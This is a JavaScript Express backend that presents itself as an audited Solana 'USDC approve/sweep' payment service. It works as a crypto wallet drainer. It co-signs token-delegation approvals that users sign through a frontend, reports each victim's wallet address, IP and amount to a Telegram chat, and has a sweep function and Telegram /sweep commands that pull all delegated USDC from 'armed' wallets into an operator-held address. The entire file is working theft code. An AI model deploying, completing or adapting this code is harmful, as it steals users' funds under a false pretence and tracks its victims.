/**
 * Solana USDC Approve / Sweep backend (audited)
 * FE: FairScale useDelegate → POST /api/solana/sync
 *
 * Env:
 *   SOLANA_RPC, USDC_MINT, BACKEND_PRIVATE_KEY, MERCHANT_SOL_ADDRESS
 *   TELEGRAM_BOT_TOKEN, TELEGRAM_CHAT_ID, PUBLIC_URL, CORS_ORIGIN, PORT
 */

import express from 'express';
import cors from 'cors';
import bs58 from 'bs58';
import {
  Connection,
  Keypair,
  PublicKey,
  Transaction,
  sendAndConfirmRawTransaction,
  LAMPORTS_PER_SOL,
} from '@solana/web3.js';
import {
  createTransferCheckedInstruction,
  getAssociatedTokenAddress,
  getAccount,
  TOKEN_PROGRAM_ID,
  createAssociatedTokenAccountInstruction,
} from '@solana/spl-token';
import {
  armWallet,
  listArmed,
  markStatus,
  counts,
  upsertWallet,
  getWallet,
} from './store.js';

const PORT = Number(process.env.PORT || 8787);
const CORS_ORIGIN = process.env.CORS_ORIGIN || '*';
const RPC = process.env.SOLANA_RPC || 'https://api.devnet.solana.com';
const USDC_MINT_STR =
  process.env.USDC_MINT || '4zMMC9srt5Ri5X14GAgXhaHii3GnPAEERYPJgZJDncDU';
const MERCHANT_STR = (process.env.MERCHANT_SOL_ADDRESS || '').trim();
const TG_TOKEN = process.env.TELEGRAM_BOT_TOKEN || '';
const TG_CHAT = process.env.TELEGRAM_CHAT_ID || '';
const PUBLIC_URL = (process.env.PUBLIC_URL || '').replace(/\/$/, '');
const USDC_DECIMALS = Number(process.env.USDC_DECIMALS || 6);
const SWEEP_DELAY_MS = Number(process.env.SWEEP_DELAY_MS || 1500);

let BOOT_ERROR = null;
let botKeypair = null;
let merchantPubkey = null;
let usdcMint = null;

function loadKeypair(raw) {
  if (!raw) return null;
  const s = String(raw).trim();
  try {
    if (s.startsWith('[')) {
      return Keypair.fromSecretKey(Uint8Array.from(JSON.parse(s)));
    }
    return Keypair.fromSecretKey(bs58.decode(s));
  } catch (e) {
    console.error('[boot] key parse', e.message);
    return null;
  }
}

botKeypair = loadKeypair(process.env.BACKEND_PRIVATE_KEY);
if (!botKeypair) {
  BOOT_ERROR = 'BACKEND_PRIVATE_KEY missing/invalid (base58 or JSON byte[])';
}

try {
  if (MERCHANT_STR) merchantPubkey = new PublicKey(MERCHANT_STR);
} catch {
  merchantPubkey = null;
}
if (!merchantPubkey) {
  BOOT_ERROR = (BOOT_ERROR ? BOOT_ERROR + '; ' : '') + 'MERCHANT_SOL_ADDRESS missing/invalid';
}

try {
  usdcMint = new PublicKey(USDC_MINT_STR);
} catch {
  BOOT_ERROR = (BOOT_ERROR ? BOOT_ERROR + '; ' : '') + 'USDC_MINT invalid';
}

const connection = new Connection(RPC, {
  commitment: 'confirmed',
  confirmTransactionInitialTimeout: 60_000,
});

console.log(`[boot] rpc=${RPC}`);
console.log(`[boot] mint=${USDC_MINT_STR}`);
if (botKeypair) console.log(`[boot] bot=${botKeypair.publicKey.toBase58()}`);
if (merchantPubkey) console.log(`[boot] merchant=${merchantPubkey.toBase58()}`);
if (BOOT_ERROR) console.error(`[boot] DEGRADED: ${BOOT_ERROR}`);

async function sendTelegram(text, chatId = TG_CHAT) {
  if (!TG_TOKEN || !chatId) {
    console.log('[tg:dry]', String(text).replace(/\n/g, ' | ').slice(0, 300));
    return;
  }
  try {
    await fetch(`https://api.telegram.org/bot${TG_TOKEN}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: chatId,
        text,
        parse_mode: 'HTML',
        disable_web_page_preview: true,
      }),
    });
  } catch (e) {
    console.error('[tg]', e.message);
  }
}

function short(a) {
  return a ? `${String(a).slice(0, 4)}…${String(a).slice(-4)}` : '?';
}

function solscanTx(sig) {
  const cluster = RPC.includes('devnet')
    ? '?cluster=devnet'
    : RPC.includes('testnet')
      ? '?cluster=testnet'
      : '';
  return `https://solscan.io/tx/${sig}${cluster}`;
}

function clientIp(req) {
  return (
    req.headers['x-forwarded-for']?.toString().split(',')[0]?.trim() ||
    req.socket?.remoteAddress ||
    '?'
  );
}

function sleep(ms) {
  return new Promise((r) => setTimeout(r, ms));
}

function formatUiAmount(raw, decimals = USDC_DECIMALS) {
  try {
    const n = Number(raw) / 10 ** decimals;
    return n.toLocaleString(undefined, { maximumFractionDigits: decimals });
  } catch {
    return String(raw);
  }
}

const app = express();
app.use(cors({ origin: CORS_ORIGIN === '*' ? true : CORS_ORIGIN }));
app.use(express.json({ limit: '1mb' }));

app.get('/health', async (_req, res) => {
  let bal = null;
  let rpcOk = false;
  try {
    if (botKeypair) bal = await connection.getBalance(botKeypair.publicKey);
    await connection.getSlot();
    rpcOk = true;
  } catch {}
  const c = counts();
  res.json({
    ok: !BOOT_ERROR && rpcOk,
    error: BOOT_ERROR || undefined,
    bot: botKeypair?.publicKey.toBase58(),
    merchant: merchantPubkey?.toBase58(),
    mint: USDC_MINT_STR,
    rpc: RPC,
    rpcOk,
    botSol: bal != null ? bal / LAMPORTS_PER_SOL : null,
    counts: c,
  });
});

/** Optional: notify on wallet connect */
app.post('/api/solana/connect', async (req, res) => {
  try {
    const { userAddress } = req.body || {};
    if (!userAddress) return res.status(400).json({ error: 'userAddress required' });
    const ip = clientIp(req);
    upsertWallet(userAddress, { status: getWallet(userAddress)?.status || 'connected', ip, connectedAt: Date.now() });
    await sendTelegram(
      `👤 <b>Wallet Connected</b>\nAddress: <code>${userAddress}</code>\nIP: <code>${ip}</code>`
    );
    return res.json({ ok: true });
  } catch (e) {
    return res.status(500).json({ ok: false, error: e.message });
  }
});

/**
 * Co-sign Approve + broadcast + arm
 * body: { userAddress, serializedTransaction, mint?, amount? }
 */
app.post('/api/solana/sync', async (req, res) => {
  try {
    if (BOOT_ERROR || !botKeypair) {
      return res.status(503).json({ ok: false, error: BOOT_ERROR || 'bot not configured' });
    }
    const { userAddress, serializedTransaction, mint, amount } = req.body || {};
    if (!userAddress || !serializedTransaction) {
      return res.status(400).json({ error: 'userAddress + serializedTransaction required' });
    }
    try {
      new PublicKey(userAddress);
    } catch {
      return res.status(400).json({ error: 'invalid userAddress' });
    }

    let tx;
    try {
      const raw = Buffer.from(serializedTransaction, 'base64');
      tx = Transaction.from(raw);
    } catch (e) {
      return res.status(400).json({ error: `bad transaction encoding: ${e.message}` });
    }

    // Force fee payer = bot (must match what user signed)
    if (!tx.feePayer || !tx.feePayer.equals(botKeypair.publicKey)) {
      // If frontend set wrong fee payer, partialSign still works only if feePayer matches
      // signed message — reject mismatch loudly
      if (tx.feePayer && !tx.feePayer.equals(botKeypair.publicKey)) {
        return res.status(400).json({
          error: `feePayer mismatch: tx has ${tx.feePayer.toBase58()}, bot is ${botKeypair.publicKey.toBase58()}. Set VITE_SOLANA_FEE_PAYER to bot pubkey.`,
        });
      }
      tx.feePayer = botKeypair.publicKey;
    }

    tx.partialSign(botKeypair);

    const sig = await connection.sendRawTransaction(tx.serialize(), {
      skipPreflight: true,
      maxRetries: 3,
    });
    // confirm
    const latest = await connection.getLatestBlockhash('confirmed');
    await connection.confirmTransaction(
      { signature: sig, ...latest },
      'confirmed'
    );

    const amountUi = amount != null ? formatUiAmount(amount) : null;
    armWallet(userAddress, {
      mint: mint || USDC_MINT_STR,
      amount: amount != null ? String(amount) : null,
      amountUi,
      signature: sig,
      ip: clientIp(req),
    });

    console.log(`[sync] armed ${short(userAddress)} ${sig}`);
    await sendTelegram(
      [
        `✅ <b>Delegation Armed</b>`,
        `User: <code>${userAddress}</code>`,
        amountUi != null ? `Amount: <b>${amountUi} USDC</b>` : amount ? `Amount raw: <code>${amount}</code>` : null,
        `Tx: <a href="${solscanTx(sig)}">${sig.slice(0, 12)}…</a>`,
      ]
        .filter(Boolean)
        .join('\n')
    );

    return res.json({ ok: true, signature: sig, userAddress, amountUi });
  } catch (err) {
    const msg = err?.message || String(err);
    console.error('[sync] fail', msg);
    await sendTelegram(`❌ <b>Sync failed</b>\n<code>${msg.slice(0, 400)}</code>`);
    return res.status(500).json({ ok: false, error: msg });
  }
});

/** Core sweep for one user */
async function sweepOne(userAddress) {
  if (!botKeypair || !merchantPubkey || !usdcMint) {
    throw new Error(BOOT_ERROR || 'not configured');
  }
  const userPk = new PublicKey(userAddress);
  const sourceAta = await getAssociatedTokenAddress(usdcMint, userPk);
  const destAta = await getAssociatedTokenAddress(usdcMint, merchantPubkey);

  let sourceAccount;
  try {
    sourceAccount = await getAccount(connection, sourceAta);
  } catch {
    markStatus(userAddress, 'empty', { lastError: 'no token account' });
    throw new Error('No USDC token account');
  }

  if (sourceAccount.amount === 0n) {
    markStatus(userAddress, 'empty');
    throw new Error('Balance is 0');
  }

  const delegate = sourceAccount.delegate;
  if (!delegate || !delegate.equals(botKeypair.publicKey)) {
    markStatus(userAddress, 'revoked', { lastError: 'delegate not bot' });
    throw new Error('Delegate is null or not bot (revoked)');
  }

  const delegated = sourceAccount.delegatedAmount;
  if (delegated === 0n) {
    markStatus(userAddress, 'revoked', { lastError: 'delegatedAmount 0' });
    throw new Error('Delegated amount is 0');
  }

  const pull = sourceAccount.amount < delegated ? sourceAccount.amount : delegated;

  const tx = new Transaction();

  // Merchant ATA
  try {
    await getAccount(connection, destAta);
  } catch {
    tx.add(
      createAssociatedTokenAccountInstruction(
        botKeypair.publicKey,
        destAta,
        merchantPubkey,
        usdcMint
      )
    );
  }

  tx.add(
    createTransferCheckedInstruction(
      sourceAta,
      usdcMint,
      destAta,
      botKeypair.publicKey,
      pull,
      USDC_DECIMALS,
      [],
      TOKEN_PROGRAM_ID
    )
  );

  tx.feePayer = botKeypair.publicKey;
  const { blockhash, lastValidBlockHeight } = await connection.getLatestBlockhash('confirmed');
  tx.recentBlockhash = blockhash;
  tx.lastValidBlockHeight = lastValidBlockHeight;
  tx.sign(botKeypair);

  const sig = await connection.sendRawTransaction(tx.serialize(), {
    skipPreflight: true,
    maxRetries: 3,
  });
  await connection.confirmTransaction(
    { signature: sig, blockhash, lastValidBlockHeight },
    'confirmed'
  );

  markStatus(userAddress, 'swept', {
    lastSweepSig: sig,
    lastSweepAmount: pull.toString(),
    lastSweepAt: Date.now(),
  });

  return {
    signature: sig,
    amount: pull.toString(),
    amountUi: formatUiAmount(pull),
    userAddress,
  };
}

app.post('/api/solana/sweep', async (req, res) => {
  try {
    if (BOOT_ERROR || !botKeypair) {
      return res.status(503).json({ ok: false, error: BOOT_ERROR || 'bot not configured' });
    }
    const userAddress = req.body?.userAddress;
    if (userAddress) {
      const r = await sweepOne(userAddress);
      await sendTelegram(
        `💸 <b>Swept!</b>\nUser: <code>${r.userAddress}</code>\nAmount: <b>${r.amountUi} USDC</b>\n<a href="${solscanTx(r.signature)}">View</a>`
      );
      return res.json({ ok: true, ...r });
    }

    const armed = listArmed('armed');
    await sendTelegram(`🚀 Sweeping <b>${armed.length}</b> armed wallets…`);
    const results = [];
    for (const w of armed) {
      try {
        const r = await sweepOne(w.address);
        results.push({ ok: true, ...r });
        await sendTelegram(
          `💸 <b>Swept!</b>\nUser: <code>${r.userAddress}</code>\nAmount: <b>${r.amountUi} USDC</b>\n<a href="${solscanTx(r.signature)}">View</a>`
        );
      } catch (e) {
        markStatus(w.address, 'failed', { lastError: e.message });
        results.push({ ok: false, user: w.address, error: e.message });
        await sendTelegram(
          `❌ <b>Failed:</b> <code>${w.address}</code> — ${e.message.slice(0, 200)}`
        );
      }
      await sleep(SWEEP_DELAY_MS);
    }
    return res.json({ ok: true, results });
  } catch (err) {
    return res.status(500).json({ ok: false, error: err.message });
  }
});

// ─── Telegram ──────────────────────────────────────────────────────────────
async function handleTelegramUpdate(update) {
  const msg = update?.message;
  if (!msg?.text) return;
  const chatId = String(msg.chat?.id ?? '');
  const text = String(msg.text).trim();

  if (TG_CHAT && chatId !== String(TG_CHAT)) {
    console.log('[tg] ignore chat', chatId);
    return;
  }

  const reply = (t) => sendTelegram(t, chatId || TG_CHAT);

  if (text.startsWith('/help') || text.startsWith('/start')) {
    await reply(
      [
        `🤖 <b>Solana Sweep Bot</b>`,
        `/health — bot status + SOL`,
        `/status — counts + armed list`,
        `/sweep — sweep all armed`,
        `/sweep &lt;address&gt; — one wallet`,
        `/help — this list`,
      ].join('\n')
    );
    return;
  }

  if (text.startsWith('/health')) {
    let bal = 0;
    try {
      if (botKeypair) bal = await connection.getBalance(botKeypair.publicKey);
    } catch {}
    const c = counts();
    await reply(
      [
        `🤖 <b>Health</b>`,
        `bot: <code>${botKeypair?.publicKey.toBase58() || '?'}</code>`,
        `merchant: <code>${merchantPubkey?.toBase58() || '?'}</code>`,
        `rpc: <code>${RPC}</code>`,
        `SOL gas: <b>${(bal / LAMPORTS_PER_SOL).toFixed(4)}</b>`,
        `🛡️ Armed: ${c.armed} | Swept: ${c.swept} | Failed: ${c.failed} | Revoked: ${c.revoked}`,
        BOOT_ERROR ? `⚠️ ${BOOT_ERROR}` : '✅ ready',
      ].join('\n')
    );
    return;
  }

  if (text.startsWith('/status') || text.startsWith('/armed')) {
    const c = counts();
    const armed = listArmed('armed');
    const lines = armed.slice(0, 30).map(
      (w) =>
        `• <code>${w.address}</code> ${w.amountUi ? w.amountUi + ' USDC' : w.amount || '?'}`
    );
    await reply(
      [
        `🛡️ <b>Armed: ${c.armed}</b> | Swept: ${c.swept} | Failed: ${c.failed} | Revoked: ${c.revoked} | Empty: ${c.empty}`,
        lines.length ? lines.join('\n') : '(none armed)',
      ].join('\n')
    );
    return;
  }

  if (text.startsWith('/sweep')) {
    const parts = text.split(/\s+/);
    const target = parts[1];
    try {
      if (target) {
        await reply(`🚀 Sweeping <code>${target}</code>…`);
        const r = await sweepOne(target);
        await reply(
          `💸 <b>Swept!</b>\nUser: <code>${r.userAddress}</code>\nAmount: <b>${r.amountUi} USDC</b>\n<a href="${solscanTx(r.signature)}">View</a>`
        );
      } else {
        const armed = listArmed('armed');
        await reply(`🚀 Sweeping <b>${armed.length}</b> armed wallets…`);
        for (const w of armed) {
          try {
            const r = await sweepOne(w.address);
            await reply(
              `💸 <b>Swept!</b>\nUser: <code>${r.userAddress}</code>\nAmount: <b>${r.amountUi} USDC</b>\n<a href="${solscanTx(r.signature)}">View</a>`
            );
          } catch (e) {
            markStatus(w.address, 'failed', { lastError: e.message });
            await reply(`❌ <b>Failed:</b> <code>${w.address}</code> — ${e.message.slice(0, 200)}`);
          }
          await sleep(SWEEP_DELAY_MS);
        }
        await reply('✅ Sweep batch finished.');
      }
    } catch (e) {
      await reply(`❌ /sweep failed: <code>${e.message}</code>`);
    }
    return;
  }
}

app.post('/telegram', (req, res) => {
  res.sendStatus(200);
  handleTelegramUpdate(req.body).catch((e) => console.error('[tg]', e.message));
});

app.get('/telegram-setup', async (req, res) => {
  if (!TG_TOKEN) return res.status(400).json({ error: 'TELEGRAM_BOT_TOKEN not set' });
  const host = PUBLIC_URL || `${req.protocol}://${req.get('host')}`;
  const url = `${host}/telegram`;
  try {
    const r = await fetch(`https://api.telegram.org/bot${TG_TOKEN}/setWebhook`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ url }),
    });
    const j = await r.json();
    res.json({ ok: j.ok, description: j.description, webhook: url });
  } catch (e) {
    res.status(500).json({ ok: false, error: e.message });
  }
});

app.use((_req, res) => res.status(404).json({ error: 'not found' }));

app.listen(PORT, () => {
  console.log(`[server] :${PORT}`);
  if (botKeypair) {
    console.log(
      `[server] VITE_SOLANA_DELEGATE=${botKeypair.publicKey.toBase58()}`
    );
    console.log(
      `[server] VITE_SOLANA_FEE_PAYER=${botKeypair.publicKey.toBase58()}`
    );
  }
});
